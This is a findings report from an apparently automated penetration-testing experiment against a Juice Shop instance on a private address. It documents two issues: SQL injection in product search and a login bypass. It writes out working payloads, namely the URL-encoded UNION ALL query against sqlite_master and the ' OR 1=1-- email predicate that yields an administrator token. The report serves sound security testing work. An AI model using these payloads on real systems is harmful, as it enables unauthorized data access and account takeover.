# 실험 #002 발견 취약점 티켓 상세 (Findings)

실험 #002 (Task #2 + Task #3)에서 기록된 취약점 **2건** 상세입니다.

---

<a id="finding-12"></a>
## Finding #12 (Task #3): Anonymous SQL injection exposes SQLite Users table schema in product search

| 항목 | 값 |
|---|---|
| **심각도 (Severity)** | 🟡 Medium |
| **취약점 분류 (`vulnclass`)** | `sql_injection` |
| **검증 상태** | `verified` (POE Level `3`) |
| **탐지 워커** | `work#2` |
| **발견 시각 (UTC)** | `2026-12-28T20:40:59.191664+00:00` |

### 요약 (Summary)

The unauthenticated GET product-search q parameter is interpolated into SQL, allowing crafted predicates and a UNION ALL against sqlite_master; the endpoint returned the Users table CREATE TABLE definition, including sensitive column names. Proof is bounded to schema extraction; no user records were retrieved, and the tested timing vector did not work.

### 재현 증거 (Evidence)

```text
Proof basis: executed-live. Anonymous baseline GET /rest/products/search?q=juice returned product records (exchange 1798490318-1440). A true predicate request returned 34,158 bytes of products (1798490332-1456), while a false predicate returned an empty 30-byte response (1798490332-1457). The schema extraction request (1798490377-1472) returned HTTP 200 and one data row containing the exact `CREATE TABLE Users` definition with columns including username, email, password, role, deluxeToken, totpSecret, and isActive. Measured impact: one Users table schema definition returned (1 of 1 bounded schema extraction request); no account rows or timing effect are claimed. The 1-second timing checks were inconclusive/negative (1798490327-1449 through -1453).
```

### 신뢰도 근거 (Confidence Rationale)

Reachability is demonstrated by anonymous GET exchanges on the in-scope product-search endpoint. No credentials or user interaction were required. The target itself returned a sqlite_master table-definition row for a crafted UNION ALL request, while the false predicate produced an empty result and the true predicate returned a much larger product set, making benign search behavior an implausible explanation. The captured exchange shows the exact response; impact is bounded to one returned Users schema definition, not demonstrated extraction of user rows. The timing vector did not work and is not part of the claim.

### 캡처된 HTTP 트래픽 증거 (5건)

| 역할 (`role`) | Method | URL | Status | Req/Resp (bytes) | 메모 |
|---|---|---|---|---|---|
| `baseline` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=juice` | `200` | 0 / 20367 | Unauthenticated normal search control response. |
| `proof` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=%25%27%20OR%201%3D1%29%29%20--%20` | `200` | 0 / 34158 | True predicate produced an expanded product result set, supporting SQL expression control. |
| `verification` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=%25%27%20AND%201%3D0%29%29%20--%20` | `200` | 0 / 30 | False predicate returned an empty result for comparison with the true predicate. |
| `proof` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=%25%27%20AND%201%3D0%29%29%20UNION%20ALL%20SELECT%201%2Csql%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%20FROM%20sqlite_master%20WHERE%20type%3D%27table%27%20LIMIT%201--%20` | `200` | 0 / 677 | UNION ALL query against sqlite_master returned the Users CREATE TABLE schema definition in the JSON response. |
| `supporting` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=juice%27` | `500` | 0 / 333 | Single quote caused SQLITE_ERROR and the response disclosed the constructed SQL statement. |

---

<a id="finding-13"></a>
## Finding #13 (Task #3): Unauthenticated login injection issues administrator session

| 항목 | 값 |
|---|---|
| **심각도 (Severity)** | 🟡 Medium |
| **취약점 분류 (`vulnclass`)** | `authentication_bypass` |
| **검증 상태** | `unverified` (POE Level `3`) |
| **탐지 워커** | `work#2` |
| **발견 시각 (UTC)** | `2026-12-28T20:53:03.728133+00:00` |

### 요약 (Summary)

An unauthenticated SQL-injection predicate in the email field of POST /rest/user/login bypasses the invalid-password check and issues a JWT for the administrator account. Replaying that exact issued token as the application's token cookie authenticates as admin on /rest/user/whoami. This confirms administrator identity/session issuance; no administrator-only backend operation or resulting protected data access or mutation was demonstrated.

### 재현 증거 (Evidence)

```text
Proof basis: executed-live, using captured exchanges only. POST /rest/user/login with invalid credentials returned HTTP 401 (`Invalid email or password.`) in exchange 1798490706-1479. One request to the same endpoint with email predicate `' OR 1=1--` and invalid password returned HTTP 200 with an administrator identity and JWT (1798490739-1481). Reusing the issued JWT as the application's `token` cookie on GET /rest/user/whoami returned `{"user":{"id":1,"email":"admin@juice-sh.op","lastLoginIp":"","profileImage":"assets/public/images/uploads/defaultAdmin.png"}}` (1798490811-1489); the anonymous control returned `{"user":{}}` (1798490660-1476). Measured impact: 1/1 injected login attempt issued an administrator token, versus 0/1 invalid-credential control; 1/1 replay of the issued token identified the caller as admin. No administrator-only operation, resource access, or mutation was tested or is claimed.
```

### 검증 노트 (Verification Note)

no evidence quotes provided

### 신뢰도 근거 (Confidence Rationale)

Captured live traffic shows invalid credentials returning 401, the same route with an injected email predicate returning 200 plus an administrator JWT, and that exact issued token in the app's token cookie returning user id 1/admin from /rest/user/whoami. This proves unauthenticated acquisition of an administrator identity, not use of any administrator-only backend operation; the finding is limited to the authentication bypass and does not claim further privileged data access or mutation.

### 캡처된 HTTP 트래픽 증거 (4건)

| 역할 (`role`) | Method | URL | Status | Req/Resp (bytes) | 메모 |
|---|---|---|---|---|---|
| `baseline` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `401` | 56 / 26 | Invalid-credentials control on the login endpoint returned 401. |
| `proof` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `200` | 43 / 784 | Injected email predicate with invalid password returned 200 and an administrator identity/JWT. |
| `baseline` | `GET` | `http://192.168.75.31:3001/rest/user/whoami` | `200` | 0 / 11 | Anonymous identity baseline returned an empty user object. |
| `verification` | `GET` | `http://192.168.75.31:3001/rest/user/whoami` | `200` | 0 / 125 | The login-issued JWT as token cookie returned the administrator identity. |

---
